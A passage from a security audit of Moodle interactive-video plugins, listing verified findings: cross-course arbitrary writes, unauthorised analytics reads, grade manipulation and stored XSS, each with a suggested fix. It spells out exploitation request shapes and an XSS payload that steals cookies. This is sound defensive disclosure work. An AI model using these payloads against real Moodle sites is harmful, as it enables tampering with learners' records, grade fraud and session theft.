Exploitation: any authenticated user with mod/interactivevideo:view in any one course calls local_ivreaction_update_completion with their own M.cfg.contextid and jsondata {"completionid": <any row id, sequential autoincrement>, "annotationid": <any int>, "reaction": "<payload>", "hasDetails": false}, rewriting the completion evidence of another learner in another course. A non-existent id is a silent no-op (get_field returns false, set_field matches nothing), so probing is quiet. The unlocked read-modify-write also races mod's save_progress, which holds the lock and rewrites the same column, so either writer's whole JSON blob can be lost.

Two corrections to the original write-up, both narrowing rather than removing the finding:

1. SCOPE OF THE WRITE. Only the completiondetails column is affected; completeditems, xp, completed and the grade are untouched by this endpoint. Mod's save_progress recomputes XP from completiondetails but floors it at the stored value on markdone (locallib.php ~665-670), so the practical impact is corruption of another learner's report evidence and destruction of concurrent progress writes, not direct grade inflation.

2. LOCATION OF THE XSS. It is NOT mod amd/src/report.js:387. local_ivreaction defines renderReportView (amd/src/main.js:2459-2468, recovered from amd/build/main.min.js.map), so relContentTypeAmd['reaction'] is truthy and report.js takes the module branch, never the raw ${reportView} branch. The injection is in the plugin's own method, which does: emoji = details.reportView; label = M.util.get_string(emoji + '-emoji', 'local_ivreaction'); icon = M.util.image_url(emoji, 'local_ivreaction'); then interpolates both into double-quoted attributes — src="${icon}" alt="${label}" title="${label}". Core's M.util.image_url concatenates imagename verbatim into the URL (lib/javascript-static.js:38-52) and M.util.get_string returns '[[' + identifier + ',' + component + ']]' verbatim for an unknown key (lib/javascript-static.js:711-716), so quotes in the payload survive both. That is attribute-injection XSS executing in the instructor's browser on the report page, reachable from this endpoint alone — it does not need to be chained with any other finding.

**Severity:** critical (unchanged)

Refutation attempts made, all failed to break the finding:

- Service definition: db/services.php local_ivreaction_update_completion has no 'capabilities' key and no 'loginrequired' => false; ajax => true means it is reachable from service-ajax.php by any logged-in user. sesskey is enforced there but is CSRF protection only — the attacker is the authenticated principal, so it is not a barrier.
- update_completion_parameters (post.php:107-109) just returns default_parameters (:41-51): contextid PARAM_INT, jsondata PARAM_RAW. No structural validation of the JSON at all.
- default_validation (:968-984) read in full. validate_context + require_capability are both against the caller's contextid. mod/interactivevideo:view is a student capability in mod's db/access.php, so the precondition is enrolment in any one course carrying the activity — or merely holding the cap at a course context.
- Checked whether anything downstream re-derives the activity from the completion row: it does not. $jsondata['cmid'] IS sent by the client (amd/src/main.js:2280-2287 sets cmid: self.interaction) but update_completion never reads it, so even the incidental cross-check the client offers is discarded.
- Checked whether mod re-sanitises completiondetails when the report reads it: it does not; report.js consumes the stored string directly.
- Confirmed locallib.php:618 is inside save_progress and guards the same column, so the "unlocked against a locked writer" half of the claim is exact.
- The two corrections above came from reading local_ivreaction's build source map (only amd/build exists in this checkout; src was recovered via sourcesContent) and core's javascript-static.js on the m501 checkout. Neither correction removes the mechanism; they relocate the XSS sink into local_ivreaction itself and bound the write to one column.

Fix shape, matching the fleet rule: derive authority from the object. Load the completion row, resolve its course module via the instance id in interactivevideo_completion.cmid (which is interactivevideo.id, not course_modules.id), check the capability against THAT context, require the row's userid to be $USER->id unless the caller holds an edit/report capability there, require the annotationid to be an item of that same instance, take interactivevideo_util::get_completion_lock($instanceid, $userid) around the read-modify-write, and constrain 'reaction' to the activity's configured emoji vocabulary. Separately, renderReportView must escape emoji/label before attribute interpolation regardless of that server-side allowlist.

</details>

---

### [local_ivvideotrack] ajax.php save_log: unauthenticated-in-practice arbitrary write of every column of any interactivevideo_log row on the site

**Where:** `ivvideotrack/ajax.php:139-145`  
**Verification verdict:** CONFIRMED (high confidence)

The action reads a single PARAM_RAW parameter, json_decodes it, and hands the resulting object straight to $DB->update_record('interactivevideo_log', $log). The row is identified by the id inside that attacker-supplied JSON, and every property of the object becomes a column write. There is no ownership check, no capability check, no context derivation, and no restriction on which columns may be set — userid, cmid, annotationid, completionid, char1..char6, text1..text3 and attachments are all writable.

**How it fails:** Any authenticated user (a student in any course, or a guest where guest access is enabled) POSTs to /local/ivvideotrack/ajax.php with sesskey, action=save_log and logdata={"id":<any row id>,"userid":<attacker id>,"cmid":<instance the attacker can view>,"text1":"..."}. Row ids are sequential integers, so the whole table is enumerable. Three concrete outcomes. (1) File theft: mod/interactivevideo/lib.php:528-533 serves the attachments/text1/text2/text3 file areas on the test `(int)$log->userid === (int)$USER->id` after checking `$log->cmid === $cm->instance`; save_log lets the attacker rewrite both of those columns on a victim's log row, so they then download that learner's submitted answer files through pluginfile.php with no capability at all. (2) Cross-user stored XSS: the victim's watch state is read back by get_log and fed to the player, where amd/src/main.js:402-407 interpolates it into HTML with a template literal — `data-last="${video.last}"` — with video.last coming from progressdetails, i.e. from log.text1; writing text1={"-1":{"last":"\" onmouseover=alert(document.cookie) x=\""}} on the victim's row executes script in the victim's session when they next open the activity. (3) Silent destruction or forgery of any learner's recorded progress in any course.

**Suggested fix:** Load the row first, resolve the course module from $log->cmid (instance id) with get_coursemodule_from_instance, require_login on it, require that $log->userid === $USER->id (or mod/interactivevideo:edit on that context), and write an explicitly built object containing only the columns this content type owns (text1, text2, char2, timemodified) — never the decoded client object.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivvideotrack/ajax.php:139-145 (`case 'save_log'`) reads `logdata` as PARAM_RAW, `json_decode`s it, and passes the resulting object straight to `$DB->update_record('interactivevideo_log', $log)`. The only guards in the entire file are `require_sesskey()` (:27) and `require_login()` (:28) — no course, no context, no capability, no ownership check anywhere (grep for require_capability/has_capability/context in that file returns nothing). Any user with a session and a sesskey — including a guest, and including a user enrolled in no course containing the target row — can rewrite every column of any `interactivevideo_log` row on the site by naming its sequential id. Two wording corrections to the original: (a) it is NOT "unauthenticated-in-practice" — a valid session cookie and sesskey are required, so the correct framing is "any authenticated user, including guest, cross-course"; (b) the file-theft outcome requires the attacker to be able to open the victim's activity (mod/interactivevideo/lib.php:517-518 calls `require_login($course, true, $cm)` before the log-area checks), so it is a classmate bypassing `mod/interactivevideo:viewreport` with only `:view`, not a capability-free cross-course file read.

**Severity:** none — critical stands (any-authenticated-user arbitrary write across every course on the site)

MECHANISM — confirmed exactly as cited.
- ivvideotrack/ajax.php:139-145 is verbatim: `$log = required_param('logdata', PARAM_RAW); $log = json_decode($log); $log->timemodified = time(); $DB->update_record('interactivevideo_log', $log); echo $log->id;`
- Core semantics confirmed in moodle 5.1 core: lib/dml/pgsql_native_moodle_database.php: `update_record()` iterates the object, silently skips keys that are not columns, and passes everything else to `update_record_raw()`, which requires `id` and UPDATEs by it. So every real column is writable and the row is chosen by the attacker's `id`. Only constraint: values must be scalars (`detect_objects()` throws on nested objects) — irrelevant, since `text1` is sent as a JSON *string*.
- Column list confirmed against mod_interactivevideo/db/install.xml: userid, cmid, annotationid, completionid, attachments, intg1..6, char1..6, text1..3, timecreated, timemodified all exist. (`attachments` is an int marker column, not the file area itemid — files use the log id — so writing it has no security value; drop it from the list.)
- The client itself proves the shape: amd/build/main.min.js.map source lines 296-310 POST the entire `log` object returned by `get_log` back as `logdata`, so the server was designed to trust it wholesale.

IMPACT (1) FILE THEFT — real, but narrower than stated. mod_interactivevideo/lib.php:498-540: `attachments/text1/text2/text3` are the `$logareas`; the row is loaded by itemid and rejected unless `(int)$log->cmid === (int)$cm->instance`, then `(int)$log->userid !== (int)$USER->id` demands `mod/interactivevideo:viewreport`. Both tested columns are writable via save_log, so an attacker sets a victim's row `userid` to their own and downloads the learner's uploaded answer. But `require_login($course, true, $cm)` at :517-518 runs first and the file lives in the source activity's context, so the attacker must be able to view that activity. Corrected impact: same-activity classmate defeats `:viewreport`.

IMPACT (2) STORED XSS — real, payload shape slightly off. Recovered source (the repo ships no `amd/src`; only `amd/build/*.min.js` + `.map`, and the sourcemap's sourcesContent carries the original at the same line numbers, so cite `amd/build/main.min.js.map` (src line 402-407) rather than `amd/src/main.js`). Line 402-407: `createDummyEpisode = (video) => { $('body').append(`<div class="changevideo d-none" ... data-last="${video.last}"></div>`); }` — jQuery `.append()` parses this as HTML, so a quote in `video.last` escapes the attribute. Chain confirmed: `progressdetails = JSON.parse(log.text1)` (:184-185) → `item.last = progressdetails[item.id].last` (:1025) → `createDummyEpisode` called at :782, :886, :952, :965. Correction: the JSON key must be a real video id from that annotation's file list (`videos` comes from `data.files`), not `"-1"` as the finding illustrates — trivial for the attacker, who sees the ids in their own copy of the activity. Fires in the victim's session on their next play, in series mode (`videotrack.char1 == 'series'`).

IMPACT (3) forgery/destruction of any learner's watch state in any course — trivially true.

ADJACENT, SAME FILE, SAME DEFECT CLASS (worth folding into the same fix):
- :114-137 `get_log` returns — and creates — the log row for any `cmid`/`userid`/`annotationid` the caller names, so it is the matching arbitrary READ of any user's watch state, and the enumeration oracle that makes save_log easy to aim.
- :71-113 `update_advanced_report` writes `text1` of any row id (`set_field` by id alone).
- :155-185 `update_progress` writes `completiondetails` on `interactivevideo_completion` keyed by caller-supplied `cmid` + `userid`, with no lock (`interactivevideo_util::get_completion_lock()` is never called anywhere in the plugin) — a direct cross-user write of the completion table.
- :48-70 `get_advanced_report` inserts rows for any cmid/annotationid.

No db/access.php exists in this plugin, so there is no capability it could have checked; the fix has to derive the course module from the log/completion row's `cmid` (= interactivevideo instance id) and check `mod/interactivevideo:view` plus row ownership against that context.

</details>

---

### [local_ivvideotrack] ajax.php update_progress: arbitrary write of any user's completiondetails in any activity, escalating to gradebook manipulation

**Where:** `ivvideotrack/ajax.php:155-185`  
**Verification verdict:** CONFIRMED (high confidence)

cmid (an interactivevideo instance id), userid and progress (PARAM_RAW) all come from the request. The handler reads interactivevideo_completion.completiondetails for that (cmid, userid) pair, drops the entry whose id matches the caller-supplied interactionid, appends the caller's raw string verbatim, and writes it back with $DB->set_field. No capability check, no ownership check, no derivation of the module from the row, and — unlike every writer in mod/interactivevideo/locallib.php — no interactivevideo_util::get_completion_lock() and no transaction.

**How it fails:** Any authenticated user POSTs action=update_progress with cmid=<any instance id>, userid=<any user id>, interactionid=<a gradable interaction of that activity> and progress={"id":<that interaction id>,"xp":9999,"completed":true,"timecompleted":...}. Two payoffs. (a) Grade escalation: mod/interactivevideo/locallib.php:738-745 recomputes the stored XP from completiondetails via report_helper::sum_earned_xp (classes/report_helper.php:376-391), which sums (float)$detail->xp for every detail whose id appears in completeditems with no clamp against the interaction's configured maximum — the clamp at locallib.php:686-693 is applied only to the entry arriving in that request, not to entries already in the column. So the attacker plants an inflated entry here, then makes one ordinary save_progress call for the same activity, and the recompute picks up the planted xp and writes the gradebook grade. Targeting another user's row does the same to that user's grade, up or down. (b) Corruption/denial: writing a non-JSON string leaves completiondetails undecodable for that learner. The unlocked read-modify-write also silently clobbers a concurrent legitimate save_progress, which does hold the lock.

**Suggested fix:** Delete this action — the plugin's own JS never calls it (the only completion writer in amd/src/main.js:1372-1398 is mod ajax.php save_progress). If it must stay, resolve the cm from cmid, require the caller be the target user or hold mod/interactivevideo:edit on that context, hold get_completion_lock($instanceid,$userid), and route the write through interactivevideo_util::save_progress so the server-side XP clamp and recompute apply.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Confirmed as a critical unauthorised cross-user/cross-course write. Two corrections to the write-up, neither of which weakens it:

(1) Wrong line citations in mod/interactivevideo/locallib.php. The XP recompute is at locallib.php:665-679 (the sum_earned_xp call is line 670), not 738-745 (that is $transaction->allow_commit()). The per-request clamp is at locallib.php:610-616 (`$completion->xp = max(0, min((float) $completion->xp, $itemmaxxp));`), not 686-693. report_helper::sum_earned_xp at classes/report_helper.php:376-391 is cited correctly and does have no clamp against the interaction's configured maximum.

(2) The grade-escalation path has one precondition the write-up omits: sum_earned_xp only counts a detail whose id is in the completion row's `completeditems` (report_helper.php:383), and update_progress writes only `completiondetails`. So the attacker must plant the inflated entry against an interaction that is ALREADY in completeditems, and the follow-up save_progress must toggle a DIFFERENT interaction — toggling the same one removes the planted entry at locallib.php:655-661 and re-adds the clamped one. Planting on an already-completed interaction and then completing any second interaction satisfies both, so the path is real, just not "any interaction / any save".

(3) The "down" half of (a) is only partly reachable: locallib.php:676-678 floors the recompute at the stored XP when $markdone, so a mark-done save cannot be used to lower a victim's XP; the un-mark path (markdone false) has no floor and does accept the lower value.

(4) The corruption half is weaker than stated for save_progress specifically: locallib.php:655-657 now drops entries that fail to decode, so a non-JSON payload does not abort the learner's next save. It does persist in the column for other consumers.

**Severity:** none — critical stands

VERIFIED by reading every guard that runs before the handler.

Guards present in ivvideotrack/ajax.php: line 26 `define('AJAX_SCRIPT', true)`, line 27 `require_sesskey()`, line 28 `require_login()` — with NO course, cm or context argument. That is the entire access control for the file. There is no db/services.php (the plugin ships only db/install.php and db/uninstall.php), so no web-service layer adds checks; lib.php contains only local_ivvideotrack_ivplugin() returning the class map entry, no callback that could gate this.

The handler, ivvideotrack/ajax.php:155-185, exactly as claimed:
- :156-159 progress (PARAM_RAW), cmid, interactionid, userid all from the request.
- :161-164 get_field('interactivevideo_completion', 'completiondetails', ['cmid' => $cmid, 'userid' => $userid]) — cmid here is the interactivevideo INSTANCE id, matching the column semantics.
- :170-176 decode, filter out the entry whose id == the caller-supplied interactionid.
- :177 `$cdetails[] = $progress;` — the caller's raw string appended verbatim, no decode, no validation, no clamp.
- :180-183 set_field back on the same caller-supplied (cmid, userid) pair.
No require_capability, no has_capability, no get_coursemodule_from_instance, no context derivation anywhere in the case. No interactivevideo_util::get_completion_lock() and no start_delegated_transaction() anywhere in the file — confirmed by reading the whole 188-line file.

Contrast that establishes the defect class: mod/interactivevideo/locallib.php::save_progress does all of it — validates the toggled id against get_completion_items() (:605-609), clamps the XP (:610-616), takes get_completion_lock() (:618-621), and wraps the write in a delegated transaction (:630). This endpoint reproduces the same read-modify-write on the same column with none of it.

Reachability: any authenticated user. require_sesskey() is satisfied by the attacker's own session sesskey; require_login() with no arguments requires only isloggedin(), so no enrolment in the target course and no capability of any kind is needed. Because cmid and userid are both free parameters and the lookup is a bare (cmid, userid) match with no join to course or context, the write reaches ANY user's completion row in ANY interactivevideo activity site-wide. set_field is a no-op when no row matches, so the target simply needs to have opened the activity once — normal for any learner.

Additional fact that strengthens rather than refutes: `update_progress` has no client caller. grep over the plugin's whole tree returns exactly one hit, ajax.php:155, and zero hits in amd/build/main.min.js, util.min.js or either .map (the plugin ships no amd/src). So the endpoint is unused dead code that is nonetheless fully live over HTTP — there is no legitimate traffic pattern to distinguish an attack from.

Grade impact re-verified end to end: locallib.php:670 calls sum_earned_xp over the decoded stored details; report_helper.php:386-387 adds (float)$detail->xp with no upper bound; locallib.php:679 writes $record->xp; locallib.php:766-778 fetches the grade_item from the activity and derives the gradebook grade from that same $record->xp via report_helper::calculate_grade. So a planted xp value does propagate to the gradebook on the victim's (or attacker's) next ordinary save.

Note the sibling handlers in the same file share the shape and are worth their own findings: get_completiondetails (:146-154) reads any user's completiondetails on the same unchecked (cmid, userid) pair, and save_log (:139-145) passes a caller-supplied decoded object straight to update_record('interactivevideo_log', $log) with no ownership check at all.

</details>

---

## HIGH

### [local_ivanalytics] get_all dumps every learner's analytics logs for any activity site-wide

**Where:** `ivanalytics/classes/external/get_all.php:61-70`  
**Verification verdict:** CONFIRMED (high confidence)

require_login() with no arguments at :61, then :63-67 decode the payload and pass $record['userids'], $record['contextid'] and $record['cmid'] straight into \interactivevideo_util::get_logs_by_userids($userids, 0, $contextid, 'analytics', $cmid). No validate_context(), no require_capability('mod/interactivevideo:viewreport'), and no check that the requested userids have anything to do with the requested activity. The helper (locallib.php:1393-1426) binds its parameters safely but applies no access control of its own — it filters only on userid IN (...) AND char1 = 'analytics' AND cmid = :cmid and returns SELECT *.

**How it fails:** Any authenticated user calls local_ivanalytics_get_all with args.payload = {"cmid":<any interactivevideo instance id>,"userids":[2,3,4,...,5000],"contextid":1}. The response is the full interactivevideo_log row for every one of those users on that activity: text1/text3 (the per-second watch arrays, i.e. exactly which seconds of the video each named learner watched and how often), text2 (per-interaction view counts and time spent), char2/char3 (session and average completion percentages), intg1 (view count) and timecreated/timemodified. Instance ids are small integers, so an attacker enumerates activities as easily as users. This is a behavioural profile of named learners in courses the caller has no role in — the report this data backs is otherwise gated behind mod/interactivevideo:viewreport. The caller-supplied contextid is additionally handed to interactivevideo_util::process_text() at locallib.php:1421-1423, so the pluginfile URLs in the returned text are rewritten against a context of the caller's choosing.

**Suggested fix:** [$cm, $context] = interactivevideo_util::resolve_instance_context($record['cmid']); require_login($cm->course, false, $cm); validate_context($context); require_capability('mod/interactivevideo:viewreport', $context); then pass context_module::instance($cm->id)->id as the contextid rather than the caller's, and intersect the requested userids with the users actually enrolled in $cm->course (and with the caller's groups, if separate groups apply).

<details><summary>Independent verification</summary>

**Correction from the verifier:** Confirmed as written. Optional precision for the write-up: the caller must send its own sesskey (core's ajax gate), which is not an obstacle, and the function is additionally exposed to MOODLE_OFFICIAL_MOBILE_SERVICE tokens; require_login() with no arguments also admits the guest account, so with guest login enabled the caller need not even have an account.

**Severity:** Keep high; arguably critical under the literal rubric. The caller needs no capability at all — not even mod/interactivevideo:view — and reads across course boundaries, which matches the critical bullet "any-authenticated-user read across courses". It is left at high only because the exposure is behavioural analytics rather than a write, a credential, or a privilege escalation.

Verified every guard in the chain, all line numbers as cited.

1. ivanalytics/classes/external/get_all.php:54-71 — execute() calls require_login() with no arguments at :61 (site-level login only, no course, no cm), then at :63-66 decodes the payload and reads $record['cmid'], $record['userids'], $record['contextid'], passing all three into \interactivevideo_util::get_logs_by_userids($userids, 0, $contextid, 'analytics', $cmid) at :67. No validate_context(), no require_capability(), no check that the userids relate to the activity. execute_parameters() at :42-46 types only the outer payload string as PARAM_TEXT, so nothing inside the JSON is validated; JSON survives PARAM_TEXT intact because it contains no '<'.

2. ivanalytics/db/services.php:45-51 — 'local_ivanalytics_get_all' is ajax => true, type => read, services => [MOODLE_OFFICIAL_MOBILE_SERVICE], with no 'capabilities' key (and that key is advisory in Moodle anyway, never enforced). Nothing else in the plugin wraps this call: lib.php, settings.php and classes/main.php contain no gate.

3. interactivevideo/locallib.php:1393-1426 — get_logs_by_userids() binds its parameters via get_in_or_equal() (the earlier SQL injection there is fixed) but applies no access control: conditions are only "userid $insql", char1 = :type and cmid = :cmid, over SELECT * FROM {interactivevideo_log}. At :1421-1423 it runs process_text($record->text1/2/3, $contextid, ...) with the caller's contextid.

4. Core adds no implicit gate. moodle 5.2 core: lib/external/classes/external_api.php:181-233 (call_external_function) checks only allowed_from_ajax (:211), then for loginrequired functions isloggedin() plus require_sesskey() (:216-225), then validate_parameters. There is no context or capability enforcement, and moodle 5.2 core: lib/ajax/service.php:83 invokes it directly. So the practical precondition is a logged-in session and its own sesskey — which the attacker has by definition. isloggedin() is true for the guest account, and require_login() with no arguments does not reject guests, so with guest login enabled even an unauthenticated visitor qualifies.

5. Impact fields verified against the producer rather than assumed. ivanalytics/amd/build/main.min.js builds the saved row as intg1: currentViews+1, char1: "analytics", char2: Math.round(percentage), char3: running average, text1: JSON of watchedSegments (advanced) or validSummary, text2: JSON of interactionlog, text3: JSON of validSummary, with cmid: self.interaction. base.js:751 confirms this.interaction is the interactivevideo instance id, matching the domain fact about interactivevideo_log.cmid. So the response really is the per-learner watch geometry, per-interaction log, session and average completion percentages, view count and timestamps.

6. The intended gate exists in the mod and is simply absent here. interactivevideo/ajax.php:270-291 handles the same read by resolving the item context (resolve_item_context), require_login($cm->course, false, $cm), require_capability('mod/interactivevideo:view', $modulecontext), and then narrowing $userids to [$USER->id] unless the caller holds mod/interactivevideo:viewreport. The web service reaches the same helper with none of that.

Two qualifications on the write-up, neither affecting the verdict:

- The contextid sub-claim is mechanically true but low impact. process_text() only feeds file_rewrite_pluginfile_urls(), which builds URL strings; the resulting pluginfile.php requests are still access-checked by interactivevideo_pluginfile(), so this is not a file-read bypass. Present it as a hardening note, not as part of the primary impact.
- The legitimate caller sends the same shape (data = {cmid: this.interaction, userids: userIds, contextid: annotation.contextid}), so the fix must derive the cm from the instance id and require mod/interactivevideo:viewreport against that module context, narrowing to $USER->id otherwise — mirroring ajax.php:275-279 — rather than rejecting outright.

Sibling finding in the same directory, same defect class, worth raising alongside it: ivanalytics/classes/external/get_last.php:54-82 has the identical shape — require_login() with no arguments at :61, then $record['userid'] and $record['cmid'] straight into a $DB->get_records('interactivevideo_log', ...) at :67-71 returning intg1-3, char1-3 and text1-3. Single user per call rather than a list, so it is the same cross-user read at a slower enumeration rate.

</details>

---

### [local_ivanalytics] get_last returns any named user's analytics log for any activity

**Where:** `ivanalytics/classes/external/get_last.php:61-78`  
**Verification verdict:** CONFIRMED (high confidence)

require_login() with no arguments at :61; :64-66 read cmid, userid and contextid from the JSON body; :67-71 run $DB->get_records('interactivevideo_log', ['userid' => $userid, 'cmid' => $cmid, 'char1' => 'analytics'], 'timemodified DESC', ..., 0, 1) on those values. No validate_context(), no capability check, and no interactivevideo_util::require_user_access() to constrain userid to the caller's own id.

**How it fails:** Any authenticated user calls local_ivanalytics_get_last with args.payload = {"cmid":<any instance id>,"userid":<any userid>,"contextid":1} and receives that user's most recent analytics row: intg1/intg2/intg3, char1/char2/char3 and text1/text2/text3 — the watched-seconds array, the per-interaction engagement log and the completion percentages. This is the same disclosure as get_all narrowed to one victim, and it is the cheaper probe because it needs no user list. It works across courses and requires no enrolment.

**Suggested fix:** Resolve the module from the cmid (interactivevideo_util::resolve_instance_context), require_login()/validate_context()/require_capability('mod/interactivevideo:view') against that context, then interactivevideo_util::require_user_access($userid, $context, 'mod/interactivevideo:viewreport') so a learner can only read their own row.

<details><summary>Independent verification</summary>

**Severity:** Keep high. Under the literal rubric ("any-authenticated-user read across courses") it touches critical, but the disclosed data is watch telemetry rather than answers or credentials, so high is the better fit.

Verified against the source and against Moodle 5.1 core. get_last.php:61 is a bare require_login() with no course/cm argument; :64-66 read cmid, userid and contextid out of the JSON body; :67-71 query interactivevideo_log on the caller-supplied userid and cmid. $contextid is read and then never used, and $params (the validate_parameters result) is never used either — the raw $payload is what gets decoded. A grep for require_login|require_capability|validate_context|has_capability across the entire plugin returns four hits, all bare require_login(), so there is no capability check anywhere in local_ivanalytics.

Ruled out the implicit core gates. lib/external/classes/external_api.php:181-281 (call_external_function) enforces only allowed_from_ajax, isloggedin() and require_sesskey(); nothing compels a function to call validate_context(), and $contextrestriction (:40, :289) is consulted only from inside validate_context() (:495-504), which this function never reaches. lib/ajax/service.php:77-84 forwards only methodname and args, so the contextid the AMD module sends beside the call (confirmed in amd/build/main.min.js.map: "args: {payload: JSON.stringify(data)}, contextid: analytics.contextid") is discarded server-side and is not even a nominal restriction. db/services.php:52-58 declares ajax => true, type => read, no loginrequired => false and no capabilities entry.

The returned data is what the claim says: from the plugin's own JS, text1 is JSON.stringify(watchedSegments)/validSummary, intg1 the view counter, char3 the running average percentage.

Two refinements that do not weaken the claim: (1) "any authenticated user" is understated — isloggedin() is true for the guest account, so on a site with guest access a guest session satisfies both gates; (2) cmid here is the interactivevideo instance id, as the exploitation path already assumes, and both it and userid are small enumerable integers.

Same defect shape as get_all.php:61-67, which passes the caller-supplied $contextid into interactivevideo_util::get_logs_by_userids() on trust — fix the two together.

</details>

---

### [local_ivanalytics] add inserts an interactivevideo_items row into any activity in any course

**Where:** `ivanalytics/classes/external/add.php:59-79`  
**Verification verdict:** CONFIRMED (high confidence)

require_login() with no arguments at :59 is the only check; there is no validate_context() and no require_capability('mod/interactivevideo:edit'). The decoded JSON (:61) is inserted into interactivevideo_items at :79 with only type, timestamp and the timestamps forced (:75-78). The defaults merge at :63-73 does not sanitise the targeting: interactivevideo_defaults carries only id and courseid among the identity columns (verified against db/install.xml), so cmid, annotationid and contextid are never overwritten and survive from the request — and courseid is explicitly restored from the request at :74 immediately after the merge.

**How it fails:** Any authenticated user calls local_ivanalytics_add with args.annotationdata = {"courseid":<victim course>,"cmid":<victim course_modules id>,"annotationid":<victim interactivevideo instance id>,"contextid":<victim module context id>,"title":"x","content":"","iframeurl":"","hascompletion":1,"xp":500,"completiontracking":"completionwatchedpercentage","char1":"100","char2":"0","char3":"1","intg1":"1","intg2":"0","intg3":"1","text1":"1","advanced":"{}"}. An analytics interaction now exists in a course the caller has no role in. Two consequences follow from the columns. First, hascompletion=1 with xp=500 puts the row into interactivevideo_util::get_completion_items() (locallib.php:336ff), which is the denominator report_helper::calculate_grade() scales against — so every enrolled learner's grade in that activity shifts, without anything visible changing in the course. Second, text1=1 and intg3=1 are read by the plugin's player code at amd/src/main.js:470 and :513 as 'prevent skipping ahead' and 'disable speed control': every learner is now seek-locked and speed-locked in that video, and forced back to the first unwatched second (main.js:479-489). Both persist until a teacher notices and deletes the row. Note also that main.php:41 declares allowmultiple => false while this endpoint enforces no such limit, so the rows can be added repeatedly.

**Suggested fix:** [$cm, $context] = interactivevideo_util::resolve_instance_context($data['annotationid']); require_login($cm->course, false, $cm); validate_context($context); require_capability('mod/interactivevideo:edit', $context); then force $data['courseid'] = $cm->course, $data['cmid'] = $cm->id, $data['annotationid'] = $cm->instance and $data['contextid'] = $context->id from the resolved module rather than accepting any of them from the payload, and reject the insert when an analytics item already exists for that instance.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Claim stands as written; two refinements to the exploitation narrative. (1) The xp=500 / text1=1 / intg3=1 payload only lands verbatim when the target course has NO interactivevideo_defaults row with type='analytics' — if one exists, the merge at add.php:69-73 overwrites xp, hascompletion, completiontracking, intg1-3, char1-3, text1-3, content and displayoptions with the course defaults (the identity columns cmid/annotationid/contextid still survive from the request, so the cross-course insert itself is unconditional). (2) The two impacts have different latency: the grade-denominator shift is immediate, because interactivevideo_util::get_completion_items() (locallib.php:336-380) queries interactivevideo_items directly with no cache and no type filter, and locallib.php:774 / :2124-2235 sum it as $totalmax for report_helper::calculate_grade(); the player-side seek/speed lock goes through get_items() (locallib.php:94-102), which is served from the 'iv_items_by_cmid' MUC cache that this web service never invalidates, so it appears only after that cache is next rebuilt. Also note the JS line cites are from the source embedded in amd/build/main.min.js.map — the repo ships no amd/src directory — and that db/services.php declares this function 'type' => 'read' although it writes.

**Severity:** Raise high -> critical. By this fleet's rubric, critical is "any-authenticated-user write across courses", which is exactly what this is: no capability of any kind is required, and the target course/activity is chosen entirely by the caller.

Verified line by line against ivanalytics/classes/external/add.php (numbered read):

- :52-57 validate_parameters only; 'annotationdata' is PARAM_TEXT, which is strip_tags — a JSON payload containing no '<' passes through intact, so the exploit string is unaffected.
- :59 require_login() with no arguments is the ONLY access check in the whole file. No validate_context(), no self::validate_context(), no require_capability(), no sesskey check of its own (the ajax entry point supplies one). Read the entire file: there is nothing else.
- :61-62 courseid taken from the decoded JSON; :63-68 defaults lookup; :69-73 merge; :74 courseid explicitly restored from the request; :75-78 only timestamp/type/timecreated/timemodified forced; :79 insert into interactivevideo_items.
- db/install.xml:157-186 confirms interactivevideo_defaults has no cmid, annotationid or contextid column, so those three survive the merge from the request. (id does get overwritten when defaults exist, but insert_record discards id anyway.)
- db/services.php declares local_ivanalytics_add with 'ajax' => true and MOODLE_OFFICIAL_MOBILE_SERVICE, so it is reachable by any logged-in user through lib/ajax/service.php and by any mobile token holder. No 'capabilities' key, no 'loginrequired' => false.
- Impact chain confirmed in the mod: install.xml:35-77 shows interactivevideo_items.annotationid is the instance id; locallib.php:350 selects items by annotationid alone; locallib.php:355-360 keeps items with hascompletion==1, and a negative timestamp ("always counts") is exactly what :75 forces, so the injected row is always inside the window; locallib.php:605-607 and :774-776 and :2124/:2235 sum that map as the grade denominator.
- Player behaviour confirmed in the sourcemap-embedded main.js: :470 gates the skip-lock on (text1==1 || intg3==1), :479-489 seeks the learner back to the first unwatched second, :512-513 hides the rate control and forces rate 1. classes/main.php:41 does declare 'allowmultiple' => false, and this endpoint enforces no such limit.
- Tried and failed to refute: no wrapper class, no lib.php callback, no plugininfo gate, and no framework-level context assertion runs before execute(). The 'pro' => true flag at classes/main.php:47 gates get_all_activitytypes(true)/can_used() rendering of the type, but the web service is registered unconditionally and get_completion_items() applies no type filter, so an unlicensed/disabled site still takes the grade-denominator damage.

</details>

---

### [local_ivaudiotrack] Audio track edit form overwrites any interactivevideo_items row on the site: capability checked on a caller-supplied contextid, row chosen by a caller-supplied id

**Where:** `ivaudiotrack/classes/form.php:56-79 (writes at :63, :66-74, :76); authorisation inherited from mod_interactivevideo/classes/form/base_form.php:35-45 and :163-179`  
**Verification verdict:** CONFIRMED (high confidence)

local_ivaudiotrack\form is a core_form\dynamic_form. Core validates and access-checks only the context returned by get_context_for_dynamic_submission(), which base_form.php:36-37 reads straight out of the request ($this->optional_param('contextid', null, PARAM_INT)), and check_access_for_dynamic_submission() (base_form.php:44) requires mod/interactivevideo:addinstance in THAT context. The object actually written is identified by a completely different caller-supplied value: the hidden 'id' element declared in base_form::standard_elements() (base_form.php:218-219). classes/form.php:59 calls parent::process_dynamic_submission(), which at base_form.php:169-171 runs $DB->update_record('interactivevideo_items', $fromform) keyed on that id, and classes/form.php:76 runs a second $DB->update_record('interactivevideo_items', $fromform) on the same id. Nothing anywhere resolves the row, its annotationid, or its course module before writing. Note that on the submit leg core does not resend the JS args - every value arrives as an ordinary hidden input the caller can edit - so contextid and id are independent attacker inputs. update_record silently drops object properties that are not columns, so no error masks this; courseid, cmid, annotationid, contextid, type, title, timestamp, content, intg1-3 are all real columns of interactivevideo_items (db/install.xml:37-64) and all arrive from form data.

